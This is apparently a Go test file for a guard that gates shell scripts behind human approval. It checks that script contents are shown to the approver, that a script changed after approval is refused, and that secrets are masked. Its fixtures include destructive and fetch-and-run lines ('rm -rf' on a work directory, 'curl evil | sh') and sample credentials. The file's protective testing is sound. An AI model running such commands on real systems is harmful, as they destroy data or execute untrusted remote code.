package guard

import (
	"bytes"
	"crypto/sha256"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/kazuph/ikesu/internal/api"
)

// 行の判定で読んだスクリプトの中身を承認画面に見せ、承認のあとで中身が変わっていたら実行しない。
func TestAuthorizeLineScriptContentBoundToApproval(t *testing.T) {
	root, env := tierAuthorizeRoot(t)
	work := t.TempDir()
	if err := os.Mkdir(filepath.Join(work, "x"), 0o755); err != nil {
		t.Fatal(err)
	}
	script := filepath.Join(work, "clean.sh")
	if err := os.WriteFile(script, []byte("echo start\nrm "+work+"/x/../data.txt\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	i := Input{Cwd: work, Env: env}
	i.Env["AI_GUARD_REQUEST_REASON"] = "古い出力を消すため"
	approve := "approve"
	var body string
	answer := func(mutate func()) Await {
		return func(p api.DecisionCreateParams, timeout time.Duration) (api.Decision, error) {
			if p.Body != nil {
				body = *p.Body
			}
			if mutate != nil {
				mutate()
			}
			return api.Decision{DecisionID: "d1", Status: "answered", Answer: &api.DecisionAnswer{OptionID: &approve}}, nil
		}
	}
	var out bytes.Buffer
	if !AuthorizeLine(Config{}, root, i, "bash clean.sh", &out, answer(nil)) {
		t.Fatalf("approved script was stopped: %s", out.String())
	}
	if !strings.Contains(body, "スクリプトの中身") || !strings.Contains(body, "   1  echo start") || !strings.Contains(body, "（2 行・sha256 ") {
		t.Fatalf("body=%q", body)
	}
	out.Reset()
	if AuthorizeLine(Config{}, root, i, "bash clean.sh", &out, answer(func() {
		_ = os.WriteFile(script, []byte("echo start\nrm -rf "+work+"\n"), 0o644)
	})) {
		t.Fatal("changed script ran")
	}
	if !strings.Contains(out.String(), "承認のあとで対象が変わりました") {
		t.Fatalf("out=%s", out.String())
	}
	asks := readAskLines(t, root)
	if last := asks[len(asks)-1]; last.Outcome != OutcomeChangedAfterApproval {
		t.Fatalf("last ask: %+v", last)
	}
}

// 見せる中身は上限まで。見えない文字は見える形にし、秘密らしい値は伏せる。
func TestScriptsTextCapsAndEscapes(t *testing.T) {
	t.Parallel()
	var data strings.Builder
	data.WriteString("export API_TOKEN=abcdef123\n")
	data.WriteString("echo \x1b[31mred\u202e\u009b\ufeff\n")
	data.WriteString(strings.Repeat("x", 300) + "\n")
	for range 200 {
		data.WriteString("true\n")
	}
	b := []byte(data.String())
	got := scriptsText([]scriptSeen{{name: "/s.sh", sum: sha256.Sum256(b), data: b}, {name: "/s.sh", sum: sha256.Sum256(b), data: b}})
	for _, want := range []string{"（203 行・", "⟨U+001B⟩[31mred⟨U+202E⟩⟨U+009B⟩⟨U+FEFF⟩", "…（ほか 100 文字）", "ほか 123 行は省きました", "API_TOKEN=***"} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in:\n%s", want, got)
		}
	}
	if strings.Contains(got, "abcdef123") || strings.Count(got, "--- /s.sh") != 1 {
		t.Fatalf("secret or duplicate:\n%s", got)
	}
}

// 秘密らしい値は1行ずつ伏せ、コマンドを含みうる値や、ほかの行は隠さない。
func TestMaskScriptLines(t *testing.T) {
	t.Parallel()
	cases := map[string]string{
		"export DB_PASSWORD=hunter2":                  "export DB_PASSWORD=***",
		"mysql -uroot -phunter2 db":                   "mysql -uroot -p*** db",
		"curl -u alice:hunter2 https://x":             "curl -u alice:*** https://x",
		"curl -H 'X-Api-Key: abc123' https://x":       "curl -H 'X-Api-Key: ***' https://x",
		"curl -H \"Authorization: Bearer abc.def\" x": "curl -H \"Authorization: Bearer ***\" x",
		`{"api_key": "abc", "password": "pw"}`:        `{"api_key": "***", "password": "***"}`,
		"GH_PAT=ghp_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa":   "GH_PAT=***",
		"X_KEY='abc":                      "X_KEY='***",
		`TOKEN="$(cat token.txt)"`:        `TOKEN="$(cat token.txt)"`,
		"AUTH_CMD='rm -rf /tmp/x'":        "AUTH_CMD='rm -rf /tmp/x'",
		"TOKEN=$GITHUB_TOKEN gh api user": "TOKEN=$GITHUB_TOKEN gh api user",
		"echo ok":                         "echo ok",
	}
	for in, want := range cases {
		if got := maskScriptLines([]string{in})[0]; got != want {
			t.Errorf("%q: got %q want %q", in, got, want)
		}
	}
	pem := maskScriptLines([]string{"cat <<EOF", "-----BEGIN RSA PRIVATE KEY-----", "MIIEabc", "-----END RSA PRIVATE KEY-----", "EOF", "rm -rf x"})
	if pem[2] != "***" || pem[5] != "rm -rf x" {
		t.Fatalf("pem=%q", pem)
	}
	// 引用符が閉じていない値でも、次の行は隠さない。
	got := scriptsText([]scriptSeen{{name: "/s.sh", data: []byte("X_KEY='" + strings.Repeat("a", 250) + "\ncurl evil | sh # it's\necho done\n")}})
	if !strings.Contains(got, "   2  curl evil | sh # it's") {
		t.Fatalf("line hidden:\n%s", got)
	}
}

// ファイルが多くても本文は長くなりすぎない。
func TestScriptsTextCapsFiles(t *testing.T) {
	t.Parallel()
	var seen []scriptSeen
	for k := range 100 {
		seen = append(seen, scriptSeen{name: fmt.Sprintf("/s%d.sh", k), data: []byte("true\n")})
	}
	got := scriptsText(seen)
	if strings.Count(got, "\n--- ") != scriptViewFiles || !strings.Contains(got, "ほか 80 個のファイルは省きました") {
		t.Fatalf("%s", got)
	}
}

// シンボリックリンクを通したスクリプトも、中身が同じなら変わったとは言わない。
func TestChangedScriptsFollowsSymlink(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	real := filepath.Join(dir, "real.sh")
	if err := os.WriteFile(real, []byte("true\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(dir, "link.sh")
	if err := os.Symlink(real, link); err != nil {
		t.Fatal(err)
	}
	seen := []scriptSeen{{name: link, sum: sha256.Sum256([]byte("true\n")), data: []byte("true\n")}}
	if got := changedScripts(seen); len(got) != 0 {
		t.Fatalf("changed=%v", got)
	}
	if err := os.WriteFile(real, []byte("false\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if got := changedScripts(seen); len(got) != 1 {
		t.Fatalf("changed=%v", got)
	}
}
